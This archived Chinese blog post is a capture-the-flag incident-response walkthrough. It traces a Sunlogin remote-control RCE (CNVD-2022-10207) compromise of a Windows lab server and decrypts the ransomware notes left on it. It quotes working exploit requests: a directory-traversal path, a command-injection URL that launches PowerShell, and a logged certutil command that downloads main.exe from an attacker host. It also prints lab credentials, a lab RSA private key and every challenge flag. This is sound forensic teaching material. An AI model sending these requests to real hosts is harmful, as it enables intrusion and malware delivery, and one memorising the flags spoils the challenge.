---
title: 第四章-windows实战-向日葵
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2024/07/17/%E7%AC%AC%E5%9B%9B%E7%AB%A0-windows%E5%AE%9E%E6%88%98-%E5%90%91%E6%97%A5%E8%91%B5
published_at: '2024-07-17'
archived_at: '2027-01-01'
category: 12-cryptography
tags: []
summary: 简介12345678by:https://xj.edisec.net/challenges/64服务器场景操作系统 WindowsAdministrator xj@1234561.通过本地 PC RDP到服务器并且找到黑客首次攻击成功的时间为
  为多少,将黑客首次攻击成功的时间为 作为 FLAG 提交(2028-03-2...
license: 版权归原作者所有
content_hash: sha256:7723059093cc6a2e491ae39010abf1591908d656148a5a42be12b51f21518c46
---

> **原文标题**：第四章-windows实战-向日葵
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2024/07/17/%E7%AC%AC%E5%9B%9B%E7%AB%A0-windows%E5%AE%9E%E6%88%98-%E5%90%91%E6%97%A5%E8%91%B5>
> **发布日期**：2024-07-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
by:https://xj.edisec.net/challenges/64
服务器场景操作系统 Windows
Administrator xj@123456
1.通过本地 PC RDP到服务器并且找到黑客首次攻击成功的时间为 为多少,将黑客首次攻击成功的时间为 作为 FLAG 提交(2028-03-26 08:11:25.123);
2.通过本地 PC RDP到服务器并且找到黑客攻击的 IP 为多少,将黑客攻击 IP 作为 FLAG 提交;
3.通过本地 PC RDP到服务器并且找到黑客托管恶意程序 IP 为,将黑客托管恶意程序 IP 作为 FLAG 提交;
4.找到黑客解密 DEC 文件,将黑客DEC 文件的 md5 作为 FLAG 提交;
5.通过本地 PC RDP到服务器并且解密黑客勒索软件,将桌面加密文件中关键信息作为 FLAG 提交;
```

攻击者利用的漏洞为CNVD-2022-10207
可能利用如下请求触发
**目录遍历攻击**：尝试访问和下载敏感文件

```
/CFIDE/administrator/enter.cfm?locale=../../../../../../../lib/password.properties%00en
```

**命令注入攻击**：通过 URL 参数执行系统命令

```
/check?cmd=ping..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2Fpowershell.exe+whoami
```

> 相关漏洞参考：
> [【漏洞复现】Sunlogin RCE 向日葵远程代码执行 – Adminxe’s Blog](https://www.adminxe.com/3445.html)

### 1.通过本地 PC RDP到服务器并且找到黑客首次攻击成功的时间为 为多少,将黑客首次攻击成功的时间为 作为 FLAG 提交(2028-03-26 08:11:25.123);

查看向日葵的日志文件

![image-20240717103008409](./images/01.webp)

![image-20240717111718866](./images/02.webp)

192.168.31.45正尝试着目录遍历

![image-20240717113420000](./images/03.webp)

后面尝试着RCE 发现存在session

```
flag{2024-03-26 10:16:25.585}
```

### 2.通过本地 PC RDP到服务器并且找到黑客攻击的 IP 为多少,将黑客攻击 IP 作为 FLAG 提交;

```
2024-03-26 10:16:25.585	- Info  -	[Acceptor][HTTP] new RC HTTP connection 192.168.31.45:64247, path: /check?cmd=ping..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2Fpowershell.exe+whoami, version: HTTP/1.1
```

```
flag{192.168.31.45}
```

### 3.通过本地 PC RDP到服务器并且找到黑客托管恶意程序 IP 为,将黑客托管恶意程序 IP 作为 FLAG 提交;

![image-20240717113706557](./images/04.webp)

```
内容为
/check?cmd=ping../../../../../../../../../windows/system32/WindowsPowerShell/v1.0/powershell.exe certutil -urlcache -split -f http://192.168.31.249/main.exe, plugin:check, session:sobGzXzWBfSlSbdqnmkUbJMLEjhssRx1
```

```
解释：
certutil: 这是一个Windows命令行工具，通常用于处理证书和加密服务。
-urlcache: 这是certutil命令的一个选项，用于指示certutil从URL下载文件并将其缓存在系统中。
-split: 这个选项告诉certutil将下载的文件拆分成多个部分。
-f: 这个选项用于覆盖现有文件，如果存在同名文件，则强制覆盖。
http://192.168.31.249/main.exe: 这是要下载的文件的URL地址，指示certutil下载main.exe文件并将其缓存在系统中
```

```
flag{192.168.31.249}
```

### 4.找到黑客解密 DEC 文件,将黑客DEC 文件的 md5 作为 FLAG 提交;

![image-20240717115231770](./images/05.webp)

尝试在log日志中搜索DEC 但是 没有搜索到

![image-20240717115408724](./images/06.webp)

```
ping../../../../../../../../../windows/system32/WindowsPowerShell/v1.0/powershell.exe echo 647224830 > qq.txt
```

发现攻击者尝试将一串数字写入qq.txt

尝试在QQ里搜集信息

![image-20240717115600998](./images/07.webp)

![image-20240717115715314](./images/08.webp)

将文件下载到本地 将文件进行md5

![image-20240717115957251](./images/09.webp)

```
flag{5ad8d202f80202f6d31e077fc9b0fc6b}
```

### 5.通过本地 PC RDP到服务器并且解密黑客勒索软件,将桌面加密文件中关键信息作为 FLAG 提交;

![image-20240717103120191](./images/10.webp)

![image-20240717120050372](./images/11.webp)

#### DEC.pem

```
-----BEGIN RSA Private key-----
MIICXQIBAAKBgQDWQqpkHRKtRu66MjTrNZC13A6rIlGaJBd/FYBy4ifiITasCnQE
J9aRTIYQsM5iincecnvY8xGYMg5pVTp6P4fxS4/+1bAEciRXSTCmLI8FeDd3sjOc
HTw82sG0hfnnb0b/LFhbOCk7BgLnpwvSy5za/dtVQFSDbQbQuTBp029AKwIDAQAB
AoGBAKh6952NtvgGhQZpIG+sSUSX6/jqHZzFsKw/7idoatBIKcOS3LO/19udfvZ0
8XVPSGfqwjRQvo8dHXP6juc+Odg1XOLPw4fjjJz9b9dLKCKwtIU3CwA1AmuhYNGp
1OXlHLyUaNVTN3TZN9Dn7txD4gOvLIirqbmhzy/N7PdPF5ThAkEA4MB++5DSY7Kv
MO1uHuxTr/jRy6754Mzgo0fpLBXSB13/nLMxRA6QEbigoAFpsFd36EYMKzftbezB
gx2nphvLUwJBAPQMv730MqCWjaCPLgYRV+oMU6OnOMs6+ALql+I1eVqVfBAt+5De
HMxY7mWdaR9pofzuz+6KkmwRHqKSVw45dMkCQFJ68l76B+vkoFxxVe9tRU0YIE4C
mdtA9NOXSWAPZfOkMHFeZZ8XRRHr0q7FtfasMuoAAuk9bhngQCgREvxnyNcCQGnt
trQecHMfpe2Q+CsOEBi4rP0VsiMUP14UsUQwbbIRvD3Rl6WzotBXsXJNtrk5wmPk
zD//ybo6XA+4cSztZ3ECQQC92ck1XJm7V12SOFqHcNXFoS8tFvgNQXNEahmhJ2wb
xTo0VwUhCeG1n8X5PqRn6Rcsh8YQAt924YrWtcTxrg8g
-----END RSA Private key-----
```

#### desktop.ini

```
onEDpnamFbekYxixEQ30W6ZcEXjCUrKHP+APxzuJQZD8bS+4V5Tu+7XmxT24EuNSfoGnda+obAmy2d1E2WT/0MmT4VHNIUyX15JuOcd477c7Zj5v3qtzoJk8Rmtub9RL0vDDjwYKPzyS4wxSyqhRfggenLiSFxhrY32nnf42W30=

Your files have been encrypted

X6cNmnKCuxdTl+f5XLhmYY4oFovJGebCmpP94be/VVqNQe0cLJm3RtX84MO98b8fI0zY50xC4OjK5aHOz2zFxCvxHygFR+rIgL0XC2rruzCAukTLJqjjbNRH06alTMMdrxhRVdrC73PMBQBweyProof4ZYNZ4YHnZrej6Vq/Ipr2xeUqamHkysjFPNqA8DVDuXYYlTUuDzZdPZpWM3IDbUDMNi4ilrPEe47IXAxd8nrqTHgX+3X7YiOjuayqK8li2c2xMXoXuSce+rAeNsWHv9SUEqUTP+MJHll7MGYLZSvYpkCVacP3joKJoI/bfoVRX8FlCuCMkicFnTawY0ZxKiX7f+0Wv+KYP0st5SYjWhMWklNSEEG7TH24wZeCANjf
```

#### baoleiji.txt

```
N2xTZ2Bsn2Y5lve7KZ36bgsFjqncBs55VO0zkeEIr5Iga/kbegA0BAstotBWnZ16+trNfkzl3apUobodMkC8covEo22p+kWAyVjMRyJ98EQ4Pspr/Y5HIuH0xuvPa82j7b0AMJHkyd2viuymI/mrxjJk2X0xlEE4YVioMLd22+w=

Your files have been encrypted

0sWK8adKSGh1Xaxo6n1mZFoyNDYVokXwkBhxnzxU+MEJIV44u48SdOiFzWLn849hObaP6z26lLtMnXaDUnAPuMh+nF2hw9RoAsur7KYxE8/iY/y4jOEBsHT5wvQldcNfntrDyMUCvrWTUHl2yapUmaIIf2rZsNsqMVJ9puZzp58+FJmulyC7R1C2yoP1jHhsdOkU7htbzUWWsm2ybL+eVpXTFC+i6nuEBoAYhv2kjSgL8qKBFsLKmKQSn/ILRPaRYDFP/srEQzF7Y4yZa4cotpFTdGUVU547Eib/EaNuhTyzgOGKjXl2UYxHM/v0c3lgjO7GDA9eF3a/BBXPAgtK126lUfoGK7iSAhduRt5sRP4=
```

使用在线平台进行解密：
[RSA在线加密/在线解密 公钥加密,公钥解密,私钥加密,私钥解密](https://the-x.cn/cryptography/Rsa.aspx)

![image-20240717152421258](./images/12.webp)

![image-20240717152515793](./images/13.webp)

```
分别得到
KBFKKYZKCBBUZKEC
NXVJSTQUAPGTXKSX
```

再通过aes进行解密

![image-20240717151849050](./images/14.webp)

![image-20240717151302867](./images/15.webp)

```
@suanve
时间是连续的，年份只是人类虚构出来用于统计的单位，2024年第一天和2023年最后一天，
不会有任何本质区别。你的花呗，你的客户,你的体检报告，窗外的寒风，都不会因为这是新的一年，
而停下对你的毒打。
GIVE YOU FLAG!!!!!
flag{EDISEC_15c2e33e-b93f-452c-9523-bbb9e2090cd1}
```
